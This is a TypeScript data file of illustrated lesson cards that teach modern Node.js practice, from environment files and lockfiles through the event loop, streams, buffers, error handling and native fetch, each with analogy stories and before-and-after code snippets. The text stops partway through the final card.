import { VisualStory } from '../types';

export const visualStories: Record<string, VisualStory> = {
  // Chapter 1
  'your-first-node-server-env': {
    title: 'The Barefoot Runner & The Native Gear 🏃‍♂️',
    emoji: '🌱',
    tagline: 'Why installing 15 npm packages for basic environment variables was madness, and how modern Node 24 runs clean.',
    storyScenario: 'Imagine preparing for a morning jog. In the past, you hired 3 assistants just to lace your sneakers and carry your keys (dotenv, cross-env, minimist). Modern Node 24 gives you built-in pockets: --env-file reads your environment instantly, parseArgs handles flags cleanly, and the node: prefix guarantees certified OEM parts.',
    theProblemWithoutIt: {
      codeSnippet: `// ❌ THE HEAVY LEGACY TOOLCHAIN:
// Required 3 third-party packages just to start a server:
require('dotenv').config(); // 2MB dependency tree
const argv = require('minimist')(process.argv.slice(2));
const http = require('http'); // Vulnerable to typosquatting`,
      description: 'Developers accumulated hundreds of transitive dependencies just to read a .env file or parse a CLI flag, opening doors to supply-chain vulnerabilities.'
    },
    theSolution: {
      codeSnippet: `// ✅ ZERO-DEPENDENCY MODERN RUNTIME:
// Run with: node --env-file=.env server.js
import { createServer } from 'node:http'; // Clean node: scheme
import { parseArgs } from 'node:util'; // Built-in flag parser

const PORT = Number(process.env.PORT) || 3000;
console.log('Zero external dependencies needed!');`,
      description: 'Node.js has native .env file parsing built into the C++ startup binary, util.parseArgs for CLI flags, and the node: scheme for bulletproof built-in module resolution.'
    },
    visualSteps: [
      { label: 'CLI Launch', sublabel: 'node --env-file=.env server.js', accent: 'emerald' },
      { label: 'Native C++ Priming', sublabel: 'process.env populated before JS runs', accent: 'cyan' },
      { label: 'node: Scheme Guard', sublabel: 'Resolves built-in modules without disk lookup', accent: 'purple' },
      { label: 'Instant Server Boot', sublabel: 'Zero external node_modules required', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '🎒', title: 'Swiss Army Knife', desc: 'Carrying a multi-tool in your pocket instead of hauling a 50kg steel toolbox.' },
      { icon: '🔑', title: 'Hotel Keycard', desc: 'Pre-programmed keycard opens doors without calling front desk dispatch every time.' },
      { icon: '🚗', title: 'Factory Built-in GPS', desc: 'Using the dashboard GPS screen instead of suction-cupping external phones.' },
      { icon: '📦', title: 'Pre-Packaged Kit', desc: 'Camping kit with all tools included out of the box.' }
    ],
    teachingTakeaway: 'Always use node --env-file and the node: prefix. Eliminate third-party dependencies for tasks that Node.js natively handles out of the box.'
  },

  'npm-package-json-semver': {
    title: 'The Supermarket Wishlist & The Barcode Receipt 🛒',
    emoji: '📦',
    tagline: 'Why running npm install in CI causes 2 AM outages, and how package-lock.json saves lives.',
    storyScenario: 'You send a shopping list to the grocery store asking for "a loaf of sourdough bread (version 1 or newer: ^1.0.0)". The bakery releases a brand new moldy recipe overnight, and your dinner party is ruined! package-lock.json is the exact photographic barcode receipt with SHA-512 cryptographic verification of the exact bread tested yesterday.',
    theProblemWithoutIt: {
      codeSnippet: `// ❌ THE DANGEROUS CARETRANGE DISASTER:
// package.json:
"dependencies": {
  "payment-gateway": "^2.1.0" // Allows 2.2.0!
}
// CI runs 'npm install' -> 2.2.0 is fetched with a breaking bug!
// Production crashes at 2 AM on deploy!`,
      description: 'Using npm install in CI updates packages within semver ranges (^ and ~), introducing untested minor/patch releases and malicious supply-chain updates directly into production.'
    },
    theSolution: {
      codeSnippet: `// ✅ STRICT DETERMINISTIC BUILDS:
// 1. Dockerfile / CI Pipeline:
RUN npm ci --omit=dev

// 2. package-lock.json enforces exact SHA-512 hash:
"payment-gateway": {
  "version": "2.1.0",
  "integrity": "sha512-ABc123...",
  "resolved": "https://registry.npmjs.org/..."
}`,
      description: 'npm ci completely ignores semver ranges, verifies SHA-512 integrity hashes against package-lock.json, and fails immediately if dependencies were tampered with.'
    },
    visualSteps: [
      { label: 'Git Commit', sublabel: 'package.json + package-lock.json committed', accent: 'emerald' },
      { label: 'CI Execution', sublabel: 'npm ci invoked in clean container', accent: 'cyan' },
      { label: 'SHA-512 Verification', sublabel: 'Every tarball cryptographic hash verified', accent: 'purple' },
      { label: '100% Determinism', sublabel: 'Exact same byte code deployed to production', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '🧾', title: 'Grocery Receipt', desc: 'Verifies the exact item scanned at the register matches the inventory item.' },
      { icon: '🔒', title: 'Tamper-Evident Tape', desc: 'Delivery bags sealed with security tape so you know no one opened your food.' },
      { icon: '🧬', title: 'DNA Fingerprint', desc: 'Cryptographically matching evidence to guarantee identity.' },
      { icon: '🏗️', title: 'Construction Blueprint', desc: 'Building with exact certified bolt grades specified in the structural plan.' }
    ],
    teachingTakeaway: 'Always run npm ci in CI/CD and production Dockerfiles. Never run bare npm install in automated deployment pipelines.'
  },

  'native-typescript-strip-types': {
    title: 'The Invisible Blueprint & The Red-Light Glasses 👓',
    emoji: '📝',
    tagline: 'Zero-build TypeScript in Node 24/26 LTS: Running .ts files natively without compilation lag.',
    storyScenario: 'Imagine an architect drawing building measurements on a glass window using special red pencil. When the construction robots enter, they put on red-filter sunglasses (Node.js type stripper): the red pencil marks vanish instantly, and they execute the steel structure at full speed without waiting for a printing press to re-engrave paper!',
    theProblemWithoutIt: {
      codeSnippet: `// ❌ THE BULKY TRANSPILE PIPELINE:
// 1. Install ts-node, typescript, @types/node
// 2. Configure tsconfig.json with 40 complex flags
// 3. Wait 4 seconds for transpile before script starts
// 4. Deal with ESM loader hooks & source map headaches`,
      description: 'Running small scripts or worker modules required heavy bundlers or slow transpiler wrappers like ts-node that introduced significant latency and configuration hell.'
    },
    theSolution: {
      codeSnippet: `// ✅ ZERO-BUILD NATIVE EXECUTION:
// Run directly: node --watch service.ts
interface User {
  id: string;
  name: string;
}

const user: User = { id: 'u1', name: 'Alice' };
console.log('Running TypeScript natively in V8!');`,
      description: 'Node.js includes a native type stripper that erases type annotations in nanoseconds before passing JavaScript directly to V8.'
    },
    visualSteps: [
      { label: 'TypeScript Source', sublabel: 'file.ts with interfaces & type annotations', accent: 'cyan' },
      { label: 'Native Type Stripper', sublabel: 'High-speed AST parser erases type tokens', accent: 'purple' },
      { label: 'Clean JS Bytecode', sublabel: 'Passed directly to V8 Ignition pipeline', accent: 'emerald' },
      { label: 'Instant Execution', sublabel: 'Zero build step or wait time', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '🎨', title: 'Pencil Sketch Under Oil Paint', desc: 'The artist sketches in pencil, then covers with paint; the audience sees the final masterpiece.' },
      { icon: '📐', title: 'Chalk Line on Concrete', desc: 'Builders snap a chalk line for alignment, then lay brick; the chalk washes away.' },
      { icon: '🎭', title: 'Rehearsal Stage Tape', desc: 'Actors use floor tape for positioning; during opening night, the tape is gone.' },
      { icon: '🎬', title: 'Director Script Notes', desc: 'Actor reads personal notes in margins, but speaks only the dialogue lines.' }
    ],
    teachingTakeaway: 'Use Node.js native TypeScript execution for development, scripts, and microservices. Run tsc --noEmit in your CI pipeline for static type checks.'
  },

  'node-architecture-libuv': {
    title: 'The Solo Head Chef & The 4 Scullery Maids 🍽️',
    emoji: '👨‍🍳',
    tagline: 'Why running one hyper-fast thread handles 100,000 orders while multi-threaded servers crash.',
    storyScenario: 'Imagine a gourmet restaurant with ONE genius chef (the V8 Main Thread) who only plates dishes, verifies seasonings, and coordinates tickets. For slow chores like chopping 500 onions or fetching aged cheese from the underground cellar (Disk I/O, DNS, Crypto), he kicks the chore to 4 burly kitchen helpers in the back room (Libuv Thread Pool). The chef never stops stirring the sauce.',
    theProblemWithoutIt: {
      codeSnippet: `// ❌ THE APOCALYPTIC BLOCKING CALL:
// Every incoming customer freezes until this 4GB file reads!
app.get('/report', (req, res) => {
  const data = fs.readFileSync('/var/log/huge-audit.log'); // 🛑 FREEZES ENTIRE SERVER!
  res.send(data);
});`,
      description: 'In Node.js, JavaScript execution is single-threaded. When you call synchronous blocking APIs, the entire server freezes. Zero HTTP requests, zero WebSocket heartbeats, and zero timer callbacks can execute until that disk read completes!'
    },
    theSolution: {
      codeSnippet: `// ✅ NON-BLOCKING LIBUV ASYNC OFF-LOAD:
// Main thread delegates disk I/O to Libuv and immediately serves next user!
app.get('/report', async (req, res) => {
  const data = await fs.promises.readFile('/var/log/huge-audit.log');
  res.send(data);
});`,
      description: 'Libuv delegates disk operations to its internal OS thread pool. The V8 main thread continues executing incoming requests at 60fps. When the file finishes reading, Libuv pushes a completion callback to the Poll phase queue.'
    },
    visualSteps: [
      { label: 'V8 Call Stack', sublabel: 'fs.promises.readFile() invoked', accent: 'emerald' },
      { label: 'Libuv Demultiplexer', sublabel: 'Offloads to threadpool (UV_THREADPOOL_SIZE=4)', accent: 'cyan' },
      { label: 'OS epoll / kqueue', sublabel: 'Kernel signals async I/O completion', accent: 'purple' },
      { label: 'Microtask Queue Drain', sublabel: 'Promise resolves in next event loop tick', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '☕', title: 'Starbucks Order Token', desc: 'The cashier takes your payment in 5 seconds and hands you a buzzer instead of making you wait at the register while beans grind.' },
      { icon: '📦', title: 'Amazon Package Locker', desc: 'The courier drops packages in lockers and sends SMS codes instead of knocking on 500 doors.' },
      { icon: '🏦', title: 'Bank Queue Ticket', desc: 'Take ticket #42; the teller serves others until the electronic chime calls your number.' },
      { icon: '🛎️', title: 'Hotel Concierge', desc: 'Concierge hands luggage to bellhops while remaining at the front desk to greet incoming VIP guests.' }
    ],
    teachingTakeaway: 'Never block the main thread. Always let Libuv and the OS kernel handle heavy I/O, cryptography, and DNS lookups asynchronously in the background.'
  },

  'event-loop-phases-microtasks': {
    title: 'The 6-Stop Monorail & The Sneaky Microtask VIPs 🚝',
    emoji: '⏱️',
    tagline: 'Timers, Pending I/O, Idle, Poll, Check (setImmediate), and Close callbacks.',
    storyScenario: 'Think of the Node.js Event Loop as a high-speed airport monorail stopping at 6 distinct terminals in loop order. But between EVERY single stop, sneaky VIP passengers with process.nextTick and Promise microtask badges are allowed to cut in front of the line before the train moves to the next terminal!',
    theProblemWithoutIt: {
      codeSnippet: `// ❌ THE TIMING CONFUSION TRAP:
setTimeout(() => console.log('Timeout (Timers Phase)'), 0);
setImmediate(() => console.log('Immediate (Check Phase)'));
process.nextTick(() => console.log('nextTick (VIP Microtask)'));
Promise.resolve().then(() => console.log('Promise (Microtask)'));
// In what order do these print?!`,
      description: 'Developers who assume setTimeout(fn, 0) runs immediately are shocked when setImmediate or nextTick fires earlier. Without knowing the 6 phases, timing bugs and race conditions run rampant in production.'
    },
    theSolution: {
      codeSnippet: `// ✅ DETERMINISTIC ORDER:
// 1. process.nextTick (Microtask VIP Queue 1)
// 2. Promise.then (Microtask VIP Queue 2)
// 3. Timers phase (setTimeout / setInterval)
// 4. Poll phase (I/O callbacks & incoming sockets)
// 5. Check phase (setImmediate - designed specifically for I/O cycles!)
// 6. Close phase (socket.on('close'))`,
      description: 'Microtasks (nextTick, then) drain immediately after the current operation finishes and between every event loop phase. Inside an I/O callback, setImmediate is guaranteed to fire before setTimeout!'
    },
    visualSteps: [
      { label: 'VIP Priority', sublabel: 'process.nextTick & Promise microtasks', accent: 'rose' },
      { label: '1. Timers Phase', sublabel: 'setTimeout & setInterval min-heaps', accent: 'amber' },
      { label: '4. Poll Phase', sublabel: 'Wait for incoming connections & I/O', accent: 'cyan' },
      { label: '5. Check Phase', sublabel: 'setImmediate callbacks execute cleanly', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '✈️', title: 'First Class Boarding', desc: 'VIP passengers board immediately before any general boarding group moves.' },
      { icon: '🎡', title: 'Ferris Wheel Cars', desc: 'Passengers only enter and exit when their specific cabin reaches the boarding platform.' },
      { icon: '🚦', title: 'Traffic Roundabout', desc: 'Cars cycle smoothly through exits without traffic lights blocking the center.' },
      { icon: '🏥', title: 'ER Triage Room', desc: 'Life-threatening emergencies skip past routine appointment queues.' }
    ],
    teachingTakeaway: 'Use process.nextTick sparingly (it can starve the event loop if recursed). Prefer setImmediate for deferred callbacks inside I/O handlers.'
  },

  'module-systems-cjs-esm': {
    title: 'The Walkie-Talkie vs The Fiber Optic Satellite 🛰️',
    emoji: '📻',
    tagline: 'CommonJS require() synchronous locks vs ES Modules asynchronous graph compilation.',
    storyScenario: 'CommonJS is like a push-to-talk walkie-talkie: you speak, wait, and the other person responds before anyone else can talk. ESM is fiber-optic satellite transmission: all connection routes are laid down and inspected before the first packet is fired.',
    theProblemWithoutIt: {
      codeSnippet: `// ❌ THE DUAL-PACKAGE HAZARD:
// App imports CJS version of Redux/Auth singleton
// Plugin imports ESM version of the same library
// Result: Two separate instances exist in memory! State is split!`,
      description: 'Mixing CommonJS and ESM without proper package.json exports creates duplicate singletons, breaks instanceof checks, and inflates bundle size.'
    },
    theSolution: {
      codeSnippet: `// ✅ CLEAN MODERN ESM:
// package.json: { "type": "module" }
import { createRequire } from 'node:module';
const require = createRequire(import.meta.url);

// Top-level await works out of the box!
const db = await connectToDatabase();`,
      description: 'Pure ESM provides top-level await, static tree-shaking, and clean browser interop, with createRequire available whenever legacy CJS packages must be loaded.'
    },
    visualSteps: [
      { label: 'Construction', sublabel: 'Finds all import statements and fetches files', accent: 'cyan' },
      { label: 'Instantiation', sublabel: 'Allocates memory pointers for exported variables', accent: 'purple' },
      { label: 'Evaluation', sublabel: 'Executes top-level code and populates values', accent: 'emerald' },
      { label: 'Immutable Live Bindings', sublabel: 'Exports update live without mutations', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '🔌', title: 'Universal USB-C', desc: 'One standardized connector replaces 10 proprietary charging cables.' },
      { icon: '🗺️', title: 'Pre-Trip GPS Route', desc: 'Calculating the full journey map before driving vs asking for directions at every intersection.' },
      { icon: '📚', title: 'Library Catalog Index', desc: 'Knowing which aisle every book is in before entering the library.' },
      { icon: '🚂', title: 'Coupled Train Cars', desc: 'Train cars linked securely before the locomotive pulls out of the depot.' }
    ],
    teachingTakeaway: 'Adopt "type": "module" in new projects. Use explicit file extensions in imports and top-level await for clean asynchronous bootstrapping.'
  },

  // Chapter 2
  'modern-fs-promises-path': {
    title: 'The Cross-Platform Path Wizard & The Robot Librarian 📚',
    emoji: '📂',
    tagline: 'Why string path concatenation breaks in production, and how node:fs/promises navigates safely.',
    storyScenario: 'Imagine writing an address as "123 Main St / New York" on a postcard. In London, the postman uses slashes (/), but in Tokyo, they use backslashes (\\). A robot librarian (node:path) normalizes the address automatically so your mail arrives whether the server runs on Ubuntu Linux or Windows Server.',
    theProblemWithoutIt: {
      codeSnippet: `// ❌ THE CRASHING PATH CONCATENATION:
// Works on developer's Mac, CRASHES on Windows Server!
const fullPath = __dirname + '/' + userFile;
const data = fs.readFileSync(fullPath); // FREEZES EVENT LOOP!`,
      description: 'Hardcoded path slashes break on Windows systems. Combining that with synchronous fs calls creates server-wide latency spikes.'
    },
    theSolution: {
      codeSnippet: `// ✅ CROSS-PLATFORM ASYNC PROMISES:
import { readFile, mkdir } from 'node:fs/promises';
import { join } from 'node:path';

const safePath = join(process.cwd(), 'data', userFile);
const data = await readFile(safePath, 'utf-8');`,
      description: 'node:path handles OS separators cleanly, while node:fs/promises offloads disk I/O to the Libuv thread pool without freezing user traffic.'
    },
    visualSteps: [
      { label: 'Path Normalization', sublabel: 'path.join() resolves cross-platform separators', accent: 'cyan' },
      { label: 'Threadpool Offload', sublabel: 'Libuv handles disk read on background thread', accent: 'purple' },
      { label: 'Event Loop Free', sublabel: 'Main thread processes 5,000 HTTP requests', accent: 'emerald' },
      { label: 'Promise Resolution', sublabel: 'Returns buffer/string to awaiting function', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '🌐', title: 'Universal GPS Coordinates', desc: 'Latitude and longitude work in every country regardless of local street names.' },
      { icon: '🤖', title: 'Automated Warehouse Arm', desc: 'Robot fetches pallets from high shelves while order packers prepare boxes.' },
      { icon: '📫', title: 'Postal Zip Code', desc: 'Standardized routing code directs mail to the correct regional sorting center.' },
      { icon: '🧭', title: 'Magnetic Compass', desc: 'Points true north whether you are in a forest, desert, or ocean.' }
    ],
    teachingTakeaway: 'Never concatenate path strings manually. Always use node:path and node:fs/promises for robust cross-platform operations.'
  },

  'buffers-typed-memory': {
    title: 'The Uncut Raw Diamond vs The Pre-Cut Gift Box 💎',
    emoji: '🧱',
    tagline: 'Buffer.alloc vs Buffer.allocUnsafe and the V8 C++ ArrayBuffer slab allocator.',
    storyScenario: 'When you ask for memory in C++, it gives you raw memory space that might still hold leftover credit card numbers or passwords from dead programs! Buffer.alloc zero-fills every byte with safe zeroes (clean gift box), whereas Buffer.allocUnsafe skips the scrubbing for maximum raw speed (freshly excavated diamond mine).',
    theProblemWithoutIt: {
      codeSnippet: `// ❌ THE DANGEROUS ZERO-FILL LEAK:
// Buffer.allocUnsafe does NOT clean memory!
const buf = Buffer.allocUnsafe(1024);
// If sent to a client, you might leak sensitive memory
// fragments previously used by other processes or requests!
res.send(buf); // 🚨 LEAKS RESIDUAL RAM BYTES!`,
      description: 'Buffer.allocUnsafe is up to 10x faster because it bypasses zero-filling, but sending uninitialized buffers across the network can leak passwords, private keys, or API tokens left over in raw RAM.'
    },
    theSolution: {
      codeSnippet: `// ✅ SAFE MEMORY ALLOCATION:
// 1. Safe default (zero-filled with 0x00):
const safeBuf = Buffer.alloc(1024);

// 2. High-speed allocation ONLY when immediately overwriting:
const fastBuf = Buffer.allocUnsafe(1024);
fastBuf.fill(0); // or immediately overwrite with socket.read(fastBuf)`,
      description: 'Node.js buffers live outside the V8 heap in raw C++ memory managed by the 8KB Slab Allocator (Buffer.poolSize). Use Buffer.alloc by default, and allocUnsafe only when immediately filling all bytes.'
    },
    visualSteps: [
      { label: 'Slab Allocator', sublabel: 'Pre-allocates 8KB continuous C++ RAM slab', accent: 'emerald' },
      { label: 'Zero-Fill Guard', sublabel: 'Buffer.alloc writes 0x00 to all bytes', accent: 'cyan' },
      { label: 'Raw Pointer Slice', sublabel: 'Fast zero-copy pointer manipulation', accent: 'purple' },
      { label: 'Binary Encoding', sublabel: 'Direct UTF-8 / Base64 / Hex translation', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '🧹', title: 'Hotel Bed Sheets', desc: 'A clean hotel replaces sheets between guests; allocUnsafe is jumping into unmade bed sheets.' },
      { icon: '📼', title: 'Overwritable VHS Tape', desc: 'Recording new video directly over old footage without wasting time blanking it first.' },
      { icon: '🏗️', title: 'Concrete Foundations', desc: 'Raw gravel and cement poured directly onto bedrock outside the wooden house structure.' },
      { icon: '🔐', title: 'Shredded Document Bin', desc: 'Secure organizations shred drafts so competitors cannot read discarded paper.' }
    ],
    teachingTakeaway: 'Always use Buffer.alloc for safety unless doing high-throughput streaming where you immediately overwrite every single byte from a network socket.'
  },

  'streams-backpressure': {
    title: 'The Firehose & The Teacup 🚰',
    emoji: '🌊',
    tagline: 'Why write() returns false, highWaterMark buffers, and preventing out-of-memory disasters.',
    storyScenario: 'Imagine trying to pour a 100-liter-per-second firefighter hose directly into a tiny 200ml teacup! If the hose doesn\'t pause when the teacup overflows, water floods the entire kitchen (RAM explosion!). Backpressure is the teacup yelling: "STOP! I am full (returns false)! Wait until I drain, then yell drain to start pouring again!"',
    theProblemWithoutIt: {
      codeSnippet: `// ❌ THE 2GB RAM EXPLOSION:
// Reading 5GB file into RAM in one shot:
const file = fs.readFileSync('video-4k.mp4'); // 💥 CRASH: JavaScript heap out of memory!
res.send(file);

// Or unbounded stream write without backpressure:
readable.on('data', chunk => {
  writable.write(chunk); // Ignores return value! Queues gigabytes in RAM!
});`,
      description: 'When a fast reader pushes data faster than a slow network client can download, unmanaged writes queue gigabytes in Node.js internal memory buffers, resulting in process OOM crash (Exit code 137).'
    },
    theSolution: {
      codeSnippet: `// ✅ BULLETPROOF STREAM PIPELINING:
import { pipeline } from 'node:stream/promises';

// pipeline automatically handles backpressure, pauses reader,
// waits for 'drain', and destroys all streams if error occurs!
await pipeline(
  fs.createReadStream('video-4k.mp4'),
  zlib.createGzip(),
  res
);`,
      description: 'Streams process data chunk-by-chunk (default highWaterMark: 64KB for files, 16KB for objects). Memory usage stays constant at ~20MB whether streaming a 1MB photo or a 100GB database backup!'
    },
    visualSteps: [
      { label: 'Readable Chunk', sublabel: '64KB buffer read from disk', accent: 'cyan' },
      { label: 'highWaterMark Check', sublabel: 'Socket buffer reaches capacity', accent: 'purple' },
      { label: 'Pause Producer', sublabel: 'write() returns false, pausing reader', accent: 'rose' },
      { label: 'Drain & Resume', sublabel: 'Socket flushes to wire, emitting drain', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '🚰', title: 'Toilet Cistern Ballcock', desc: 'Water inlet shuts off when tank fills, and reopens only when flushed.' },
      { icon: '🚦', title: 'Highway Metering Lights', desc: 'Ramp meters release 2 cars per green light to prevent highway gridlock.' },
      { icon: '🍔', title: 'Fast Food Kitchen Chute', desc: 'Fry cook stops wrapping burgers when the warming chute is packed.' },
      { icon: '🏭', title: 'Factory Conveyor Belt', desc: 'Belt stops when packaging robot detects boxes stacking up at the end.' }
    ],
    teachingTakeaway: 'Always use stream.pipeline or pipelineAsync. Never pipe streams with .pipe() in production because .pipe() does not clean up stream descriptors on failure.'
  },

  'web-streams-vs-node-streams': {
    title: 'The European Adapter & The Universal Power Grid 🔌',
    emoji: '🌐',
    tagline: 'Bridging WHATWG Web Streams (Fetch / Response) with Node.js Streams via Readable.fromWeb.',
    storyScenario: 'You land at Frankfurt airport with your laptop. The wall outlet is a European socket (WHATWG Web Stream), but your charger has a standard US plug (Node.js Stream). Readable.fromWeb is the universal travel adapter that lets power flow between browser standards and Node.js without blowing a circuit.',
    theProblemWithoutIt: {
      codeSnippet: `// ❌ THE STREAM TYPE MISMATCH:
const res = await fetch('https://cdn.example.com/big.zip');
// res.body is a WHATWG ReadableStream!
// Passing it directly to a Node fs.createWriteStream fails:
res.body.pipe(fs.createWriteStream('big.zip')); // TypeError: res.body.pipe is not a function!`,
      description: 'WHATWG Web Streams and Node.js Streams have different internal prototypes and method names (pipeTo vs pipe, getReader vs on). Attempting to use them interchangeably causes runtime type errors.'
    },
    theSolution: {
      codeSnippet: `// ✅ SEAMLESS STREAM INTEROP:
import { Readable } from 'node:stream';
import { pipeline } from 'node:stream/promises';

const res = await fetch('https://cdn.example.com/big.zip');
const nodeReadable = Readable.fromWeb(res.body);

await pipeline(nodeReadable, fs.createWriteStream('big.zip'));`,
      description: 'Readable.fromWeb and Readable.toWeb bridge Web Streams and Node streams bidirectionally with automatic backpressure and error teardown.'
    },
    visualSteps: [
      { label: 'Web Stream Ingress', sublabel: 'fetch() yields WHATWG ReadableStream', accent: 'cyan' },
      { label: 'Readable.fromWeb', sublabel: 'Adapts stream to Node.js Readable prototype', accent: 'purple' },
      { label: 'pipeline() Binding', sublabel: 'Connects to Node.js file system stream', accent: 'emerald' },
      { label: 'Constant RAM Write', sublabel: 'Saves multi-gigabyte download at 20MB RAM', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '🔌', title: 'USB-C to HDMI Cable', desc: 'Converts digital data packets from laptop into video signals for the television.' },
      { icon: '💱', title: 'Currency Exchange Bureau', desc: 'Exchanges foreign currency into local currency seamlessly.' },
      { icon: '🚂', title: 'Dual-Gauge Railroad Track', desc: 'Train wheels adjust to fit both narrow and standard track gauges.' },
      { icon: '📻', title: 'AM/FM Radio Tuner', desc: 'Receiver decodes both frequency and amplitude modulation bands.' }
    ],
    teachingTakeaway: 'Use Readable.fromWeb when working with native fetch response bodies in Node.js pipelines to avoid buffering entire payloads in memory.'
  },

  // Chapter 3
  'eventemitter-memory-leaks': {
    title: 'The Intercom Megaphone & The Ghost Listeners 📢',
    emoji: '🔔',
    tagline: 'Custom events, MaxListenersExceededWarning, and auto-cleaning with AbortSignal.',
    storyScenario: 'Imagine an office intercom system where 1,000 employees subscribe to listen to announcements. When 500 employees quit, their desks still have intercom speakers blaring. After 3 months, the electrical wiring overheats from driving 10,000 abandoned speakers! AbortSignal cuts the wire automatically when employees leave.',
    theProblemWithoutIt: {
      codeSnippet: `// ❌ THE LEAKING LISTENER ACCUMULATION:
server.on('connection', socket => {
  // Attaches new listener to global bus on EVERY socket:
  eventBus.on('price_update', price => socket.send(price));
  // When socket closes, listener is NEVER removed!
  // Node warning: MaxListenersExceededWarning: Possible EventEmitter memory leak!
});`,
      description: 'Attaching event listeners inside request or socket handlers without removing them on disconnect leads to exponential memory leaks and eventual process crashes.'
    },
    theSolution: {
      codeSnippet: `// ✅ AUTO-CLEAN WITH ABORTSIGNAL:
server.on('connection', socket => {
  const ac = new AbortController();

  // Listener automatically unhooks when socket closes:
  eventBus.on('price_update', price => socket.send(price), {
    signal: ac.signal
  });

  socket.on('close', () => ac.abort());
});`,
      description: 'Passing { signal } to event emitter listeners ensures automatic cleanup in a single line without manual removeListener bookkeeping.'
    },
    visualSteps: [
      { label: 'Listener Attached', sublabel: 'eventBus.on(event, fn, { signal })', accent: 'emerald' },
      { label: 'Signal Linked', sublabel: 'Bound to socket / request lifecycle', accent: 'cyan' },
      { label: 'Socket Disconnect', sublabel: 'ac.abort() dispatched', accent: 'purple' },
      { label: 'Zero Leak Cleanup', sublabel: 'Listener removed immediately from memory', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '🎟️', title: 'Temporary Gym Membership', desc: 'Keycard expires automatically after 30 days without manual cancellation.' },
      { icon: '📱', title: 'Group Chat Exit', desc: 'Leaving a chatroom stops notifications immediately.' },
      { icon: '🛎️', title: 'Hotel Do Not Disturb', desc: 'Sign on door prevents room service knocks while you sleep.' },
      { icon: '💡', title: 'Motion Sensor Light', desc: 'Turns off automatically after 5 minutes of no movement.' }
    ],
    teachingTakeaway: 'Always bind dynamic EventEmitter listeners to an AbortSignal to guarantee leak-free event-driven architectures.'
  },

  'centralized-error-handling': {
    title: 'The Blown Fuse vs The Snapped Axle 🚗',
    emoji: '💥',
    tagline: 'Operational errors vs programmer bugs: Why swallowing uncaught exceptions crashes servers.',
    storyScenario: 'A blown fuse in your car means the headlights go out: you safely pull over, replace the fuse, and keep driving (Operational Error). But if your front axle snaps at 120 km/h (Programmer Error / Uncaught Exception), you cannot slap duct tape on it and keep speeding down the highway! You must bring the vehicle to an emergency halt and restart with a fresh pod.',
    theProblemWithoutIt: {
      codeSnippet: `// ❌ THE DEADLY EMPTY CATCH TRAP:
process.on('uncaughtException', err => {
  console.log('Caught error, continuing anyway!', err);
  // Process stays alive in an unknown corrupted state!
  // Database connection pools lock up, memory leaks, requests freeze!
});`,
      description: 'Swallowing uncaught exceptions leaves the V8 engine and C++ bindings in corrupted states, leading to silent memory leaks and locked database connection pools.'
    },
    theSolution: {
      codeSnippet: `// ✅ THE SAFE GRACEFUL EXIT:
process.on('uncaughtException', err => {
  logger.fatal({ err }, 'CRITICAL: Uncaught exception! Process state corrupted.');
  // Flush logs, gracefully close server, and exit with code 1
  // Let Kubernetes / PM2 restart a pristine clean container!
  process.exit(1);
});`,
      description: 'Distinguish operational errors (throw AppError) from programmer bugs. Handle operational errors in middleware, and terminate cleanly on uncaught exceptions.'
    },
    visualSteps: [
      { label: 'Error Occurs', sublabel: 'Unexpected null pointer or rejected promise', accent: 'rose' },
      { label: 'Classification', sublabel: 'Operational error vs Programmer bug', accent: 'amber' },
      { label: 'Audit Logging', sublabel: 'Flushes structured stack trace to APM', accent: 'cyan' },
      { label: 'Orchestrator Restart', sublabel: 'Process exits cleanly (1); Kubernetes restarts pod', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '🔌', title: 'Circuit Breaker', desc: 'Trips power to a single outlet during a surge rather than burning the whole house down.' },
      { icon: '🚑', title: 'Emergency Room Triage', desc: 'Treating a cut finger on site vs sending cardiac arrest to intensive surgery.' },
      { icon: '✈️', title: 'Aircraft Engine Fail-Safe', desc: 'Pilot lands plane safely on one engine when bird strike occurs.' },
      { icon: '🖥️', title: 'Blue Screen of Death', desc: 'OS halts instantly to prevent overwriting hard drive data with garbage.' }
    ],
    teachingTakeaway: 'Never ignore or swallow uncaught exceptions. Exit with process.exit(1) and let container orchestrators spin up a fresh, healthy process.'
  },

  'native-fetch-abort-webcrypto': {
    title: 'The Built-in Microwave & The Digital Wall Safe 🔏',
    emoji: '⚡',
    tagline: 'High-speed Undici native fetch(), AbortSignal.timeout(), and Web Crypto digests.',
    storyScenario: 'Imagine renting a luxury apartment where a commercial induction cooktop and high-security digital safe are already seamlessly integrated into the kitchen counter. You don\'t need to lug in portable hotplates (Axios) or external padlock chains (CryptoJS) that clutter the room and consume extra electricity.',
    theProblemWithoutIt: {
      codeSnippet: `// ❌ THE BLOATED DEPENDENCY CHAIN:
// Installing 15MB of npm packages for simple HTTP & hashing:
const axios = require('axios');
const cryptoJs = require('crypto-js');
// Prone to supply-chain vulnerabilities and slow container boot!`,
      description: 'Legacy projects install heavy third-party HTTP clients and crypto libraries for capabilities that modern Node.js includes natively.'
    },
    theSolution: {
      codeSnippet: `// ✅ ZERO-DEPENDENCY NATIVE HTTP & CRYPTO:
// 1. Native fetch with 5-second automatic timeout:
const res = await fetch('https://api.github.com/zen', {
  signal: AbortSignal.timeout(5000)
});

// 2. High-speed SHA-256 with Web Crypto:
const hash = await crypto.subtle.digest('SHA-256', new TextEncoder().encode('secret'));`,
      description: 'Native fetch is powered by Undici for maximum throughput, and Web Crypto conforms to W3C standards across both browser and server.'
    },
    visualSteps: [
      { label: 'Native fetch()', sublabel: 'High-speed HTTP/1.1 and HTTP/2 execution', accent: 'cyan' },
      { label: 'AbortSignal.timeout', sublabel: 'Automatic timer cancellation without leaks', accent: 'purple' },
      { label: 'Web Crypto Engine', sublabel: 'Hardware-accelerated C++ SHA-256 digest', accent: 'emerald' },
      { label: 'Portable Standard', sublabel: 'Runs identically in Node, Deno, and Browser', accent: 'emerald' }
    ],
    realLifeExamples: [
